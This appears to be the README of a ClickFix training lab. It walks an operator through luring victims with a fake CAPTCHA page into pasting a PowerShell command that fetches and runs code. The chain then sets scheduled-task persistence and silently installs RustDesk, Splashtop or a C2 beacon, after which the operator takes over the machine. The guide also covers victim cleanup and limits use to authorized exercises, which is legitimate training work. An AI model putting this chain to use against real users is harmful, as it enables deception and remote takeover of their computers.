# TTX Lab — ClickFix → Modular RMM Deployment

<p align="center">
  <img src="https://github.com/user-attachments/assets/206f4512-f775-4e4d-bb35-044194a32997" alt="ClickFix training scenario: a victim at a laptop being lured by a fake CAPTCHA hook" width="500">
</p>

One-command ClickFix training scenario. Victim pastes a command from a
fake CAPTCHA page → stage1 drops rmm.ps1 with logon persistence → the
loader fetches the selected tool's installer → the RMM agent lands and the
machine joins your RMM console.

Which RMM tool victims get is chosen interactively at setup time
(`./setup.sh`) from whatever tool modules exist in `ttx/rmm/`.
Ships with **Splashtop Streamer** (visible install wizard),
**RustDesk** (silent install), and a **Beaconator C2 beacon** (silent
PowerShell beacon that checks in with your own Beaconator C2 server); see
**EXTENDING.md** for a full
fork-and-customize guide (adding tools, changing the lure, conventions).

## Requirements
- Docker host (any Linux box, no inbound ports needed — tunnel is outbound-only)
- An account/download for whichever RMM tool you select
- One victim Windows host (ideally WITHOUT that RMM agent already installed)

## Testing the extensibility branch

The [facilitator runbook](RUNBOOK.md) covers the branch's preflight check,
local `.env` settings, facilitator dashboard, rehearsal, and reset steps.
The dashboard is at `http://localhost:3000` on the Docker host; it is not
served through the public participant tunnel.

For a normal session, copy `.env.example` to `.env`, run `bash setup.sh`, set
the selected module's values in `.env`, and run `bash preflight.sh` before
`docker compose up -d --build`. The preflight check deliberately fails when
an expected payload or deployment value is missing. You can still do the
partial lure-page test below without a complete payload by skipping preflight.

## Quick start — first-time bring-up

Everything below runs on the Docker host, from the repo root. Do the steps
in order and run the verify command in each before moving to the next.

### Step 1 — Clone the repo and confirm Docker works

    git clone https://github.com/arhodges20/ClickFix-TTX.git
    cd ClickFix-TTX
    docker compose version

If `docker compose version` errors out, install Docker (with the compose
plugin) first and come back.

### Step 2 — Place the payload binary for the tool you'll use

Each tool module lives in `ttx/rmm/<tool>/` and needs its payload binary
sitting **directly in that folder**, named **exactly** what the tool's
manifest says (Linux is case-sensitive). Pick ONE of:

**Option A — RustDesk (silent install, no wizard):**

    # Download the Windows host exe straight onto the box (~25 MB):
    wget -O ttx/rmm/rustdesk/rustdesk-host.exe \
      https://github.com/rustdesk/rustdesk/releases/download/1.5.0/rustdesk-1.5.0-x86_64.exe

(For a newer release, grab the `rustdesk-<version>-x86_64.exe` link from
github.com/rustdesk/rustdesk/releases and use that URL instead.)

**Option B — Splashtop (interactive MSI wizard):**

1. On a machine with console access, download the Streamer MSI:
   my.splashtop.com → Add/deploy remote computer → deploy by 12-digit code
   → Streamer MSI download. It arrives as a .zip — extract it.
2. Copy the extracted .msi onto the Docker host:

       # run this from wherever the extracted .msi is:
       scp streamer.msi <user>@<docker-host>:<repo-root>/ttx/rmm/splashtop/streamer.msi

**Option C — Beaconator C2 beacon (silent, payload included):**

The payload (`SimpleBeacon.ps1`) already ships with the lab, so no
host-side download is needed. Set its listener address before launching:

    # set in .env on the Docker host:
    #   BEACONATOR_SERVER=10.0.0.5
    #   BEACONATOR_PORT=5074
    #   BEACONATOR_ENCODING=plaintext
    #   BEACONATOR_INTERVAL=15

Unlike the RMM tools, the beacon does NOT call home over the quick tunnel —
it connects directly over TCP to `$C2Server:$C2Port` from the victim. The
tunnel is only used for the one-time payload download, so your Beaconator
listener just needs to be reachable from the victim network (e.g. your
ethically authorized range).

**Verify the payload for the tool you picked:**

    ls -lh ttx/rmm/rustdesk/rustdesk-host.exe
    file ttx/rmm/rustdesk/rustdesk-host.exe        # PE32+ executable

For Splashtop, check `ttx/rmm/splashtop/streamer.msi` instead. For
Beaconator, check `ttx/rmm/simplebeacon/SimpleBeacon.ps1`; it is included
in the repo. If a downloaded binary shows as zip/HTML instead of an
executable or MSI, download it again. Two common mistakes to avoid:

- the file must NOT be in a nested path like
  `ttx/rmm/rustdesk/ttx/rmm/rustdesk/rustdesk-host.exe` (this happens when
  a whole folder gets copied instead of just the file) — flat, one level;
- the name must match the manifest exactly — check with
  `grep PAYLOAD_FILE ttx/rmm/<tool>/manifest`.

You CAN launch without any payload (lure page, clipboard copy, and beacons
all work), but the victim flow will fail at the payload download step until
one is in place.

### Step 3 — Pick your RMM tool

    chmod +x setup.sh
    ./setup.sh

It scans `ttx/rmm/*/manifest` and shows a numbered menu; the payload status
for each tool is checked live on every run:

    Which RMM tool should victims receive?

      1) RustDesk Host (silent)                   [payload OK]
      2) Beaconator C2 Beacon (PowerShell, silent) [payload OK]
      3) Splashtop Streamer (MSI wizard)          [payload OK]

    Selection (1-3): 1

If your tool still says `[PAYLOAD MISSING]`, go back and re-check Step 2 —
the menu is a live filesystem check, so it flips to OK the moment the file
is in the right place with the right name.

Your choice is written to `.env` (`RMM_TOOL=...`), which Docker Compose
reads automatically. Existing deployment settings in `.env` are preserved.

### Step 4 — Validate and launch

    bash preflight.sh
    docker compose up -d --build

First run takes a minute or two (base image + cloudflared download).
Subsequent runs are fast. Give it ~15 seconds after the build finishes for
the outbound Cloudflare tunnel to come up.

### Step 5 — Confirm it's live and grab the victim URL

    docker logs ttx-lab | tail -20

You want to see this banner (the URL is new every launch):

    ==================================================
      TTX CLICKFIX LAB IS LIVE
      Active RMM:        rustdesk (RustDesk Host, silent)
      Send victims to:   https://<random>.trycloudflare.com/ttx/
      Watch beacons:     docker logs -f ttx-lab
      Facilitator view:  http://localhost:3000
      ...
    ==================================================

Troubleshooting at this stage:

- `ERROR: no tunnel URL` — wait 30 s and run the log command again; if it
  persists, check outbound internet from the host.
- `ERROR: unknown RMM_TOOL` — `.env` has a tool id with no matching module;
  re-run `./setup.sh` and pick from the list.

### Step 6 — Sanity-check that the payload is being served

Before handing the URL to a victim, confirm the container can actually
serve the selected tool's payload over the tunnel:

    URL=$(docker logs ttx-lab | grep -oE 'https://[a-z0-9-]+\.trycloudflare\.com' | head -1)
    curl -I $URL/ttx/rmm/rustdesk/rustdesk-host.exe
    # (splashtop instead: curl -I $URL/ttx/rmm/splashtop/streamer.msi)
    # (simplebeacon instead: curl -I $URL/ttx/rmm/simplebeacon/SimpleBeacon.ps1)

Expected: `HTTP/2 200` with a sane `Content-Length` (~25M for RustDesk,
~68M for Splashtop). A `404` means the payload isn't in
`ttx/rmm/<tool>/` on the host — recheck Step 2. Each victim download also
shows up as a `200` line in the docker logs.

### Step 7 — Run the exercise

- Hand the `https://<tunnel>.trycloudflare.com/ttx/` URL to your victims
  (they should paste the copied command into an elevated PowerShell)
- Follow along live:

      docker logs -f ttx-lab

- The local facilitator dashboard is at `http://localhost:3000` on the
  Docker host (server events, module status, CSV export). The lure page's
  `F` panel shows only that browser tab's copy activity.
- When the `rmm-start-<tool>` → `<tool>-installed` beacons arrive, the
  machine is in your RMM console — connect and take over

### Day-to-day command cheat sheet

    ./setup.sh                                     # re-pick the RMM tool (menu)
    docker compose up -d --build                   # launch / apply tool change
    docker compose up -d --force-recreate            # reload changed settings or payload files
    docker compose down && docker compose up -d --build   # new session URL
    docker logs -f ttx-lab                          # watch beacons live
    docker logs ttx-lab | tail -20                 # banner + victim URL

## Switching tools mid-course

Re-run the picker, then recreate the container (the tool choice is
container config, so recreate the container after changing it:

    ./setup.sh
    docker compose down && docker compose up -d --build

## Partial testing (no payload, no victim needed)

You can test everything up to (but not including) the actual payload run
without placing a payload binary or using a victim machine:

1. Get the URL and open `https://<tunnel-url>/ttx/` in a browser — the fake
   CAPTCHA page should appear with a 45-second countdown
2. Click anywhere on the page, then paste into a text editor — the
   `powershell ... stage1.ps1 ... iex` command should be on your clipboard
   (DON'T run it unless you want this machine to be a victim)
3. Press `F` — the facilitator console slides in (this browser tab's
   copy stats and event log, editable payload)

## Victim flow

1. Victim opens https://<tunnel-url>/ttx/ (fake CAPTCHA lure)
2. Copies the command, pastes into PowerShell (elevated recommended)
3. stage1 drops rmm.ps1 (logon persistence) → loader downloads the
   selected tool's `install.ps1` → payload downloads and installs
   - **splashtop**: visible MSI wizard; user clicks through + approves the
     org connection (dcode is pre-filled)
   - **rustdesk**: fully silent (`--silent-install`); nothing to click
   - **simplebeacon**: fully silent; a hidden PowerShell beacon checks in
     with your Beaconator C2 server — run commands from its console
4. Machine appears in your RMM console → connect

## Connecting to a RustDesk victim

RustDesk (on the public servers) has no team console like Splashtop —
you connect peer-to-peer with the machine's **connection ID + permanent
password**. Both are handled by the dropper:

1. **Password** — the victim-side script sets the permanent unattended
   password from `RUSTDESK_PASSWORD` in `.env` right after install.
   The source script's fallback is `ttx-lab`; preflight requires a deployment
   value. You'll see the
   `rustdesk-password-set` beacon when it's done.
2. **ID** — the script then reads the machine's connection ID and beacons
   it home. Grab it from the logs:

       docker logs ttx-lab | grep rustdesk-id

       .../beacon?s=rustdesk-id-301549035&h=WIN-LAB1&u=Administrator

3. **Connect** — open your RustDesk client, enter the ID, enter the
   password. Your client must be on the same servers the victims use:
   the public RustDesk servers by default, or your self-hosted server if
   you set `$ConfigString` in `install.ps1` (machines with a Pro config
   string also show up in the RustDesk Server Pro web console).

## Beacon sequence (in docker logs)

Common (all tools):

    stage1-start → dropped → first-exec → persist → done →
    rmm-start-<tool> → <tool>-installed

Tool-specific extras: `splashtop-wizard-launch`, `splashtop-installed`,
`rustdesk-password-set`, `rustdesk-password-failed`, `rustdesk-id-<ID>`,
`rustdesk-id-unknown`, `rustdesk-installed`,
`simplebeacon-launch`, `simplebeacon-running`,
`simplebeacon-unconfigured` (no C2 server set in `.env`),
`<tool>-already-running`, `rmm-download-failed` (payload missing on the
server), `rmm-installer-fetch-failed` (install.ps1 unreachable),
`<tool>-notready` (didn't come up within 6 min).

## How tool modules work

Each folder in `ttx/rmm/<tool>/` is a self-contained module:

    ttx/rmm/<tool>/manifest     # TOOL_ID, DISPLAY_NAME, PAYLOAD_FILE,
                                # CHECK_PROCESS, README (read by setup.sh
                                # and select-rmm.sh)
    ttx/rmm/<tool>/install.ps1  # victim-side logic; dot-sourced by rmm.ps1
                                # with $Base/$BeaconUrl/$Log/Beacon() in scope
    ttx/rmm/<tool>/<payload>    # the binary the operator places

`rmm.ps1` is a thin, tool-agnostic loader: it reads the tool id injected
by `select-rmm.sh` at container start, downloads that tool's
`install.ps1` over the tunnel, and dot-sources it. Nothing in the core
pipeline (lure page, stage1.ps1, set-url.sh) knows anything about a
specific tool.

### Adding a new RMM tool (short version)

1. `mkdir ttx/rmm/<newtool>`
2. Write `ttx/rmm/<newtool>/manifest` (copy an existing one and edit)
3. Write `ttx/rmm/<newtool>/install.ps1` — copy an existing one as a
   template; keep the `$Base`-relative download URL, the `Beacon()` calls
   (prefix your beacon names with the tool id), and a process-name check
4. Add `cleanup-scripts/tools/<newtool>.ps1` so victims can be reset
5. Place the tool's payload binary and note where to get it in the
   manifest's README line

The menu, preflight check, and served-copy step discover the module folder.
No core-script edits are needed for a module without extra settings. Full walkthrough with
field-by-field notes and testing steps: **EXTENDING.md**.

## Victim cleanup (reset a machine for a re-run)

`cleanup-scripts/cleanup-victim.ps1` removes everything this attack chain
drops on a victim: the `WindowsVerification` scheduled task, the dropped
loader + cached installer scripts, and the installed RMM agent (Splashtop
and RustDesk cleanups ship in `cleanup-scripts/tools/`). Run it elevated on
the victim:

    powershell -ExecutionPolicy Bypass -File cleanup-scripts\cleanup-victim.ps1

It is idempotent, auto-relaunches elevated if needed, and **verifies every
removal** — items that survive are flagged `[STILL ON]` and the script
exits non-zero (reboot the victim and re-run to confirm). See
`cleanup-scripts/README.md` for details and for adding cleanups for new tools.

## Session lifecycle
- New URL every launch: `docker compose down && docker compose up -d --build`
- No ports published; cloudflared quick tunnel (URLs rotate per run)
- Payloads persist on the host across rebuilds — you only place them once
  per deployment (not once per session)
- Reused victims: run `cleanup-scripts/cleanup-victim.ps1` first (kills the
  persistence task, uninstalls the RMM agent, clears Public files) — proven
  to produce a working re-run.

## License

Apache-2.0; see [LICENSE](LICENSE). Third-party RMM binaries are supplied
separately by the operator and retain their own licenses.

## Authorized use only

This project is a **training aid for cybersecurity education and tabletop
exercises** — a simulated ClickFix scenario for teaching and demonstration.
Run it only against systems you own or are explicitly authorized to test,
and hand the lure URL only to consenting participants. If you fork or
adapt it, you are responsible for complying with the policies of any
environment you run it in and with applicable law. The authors accept no
liability for misuse. See **EXTENDING.md** for guidance on making the lab
your own.
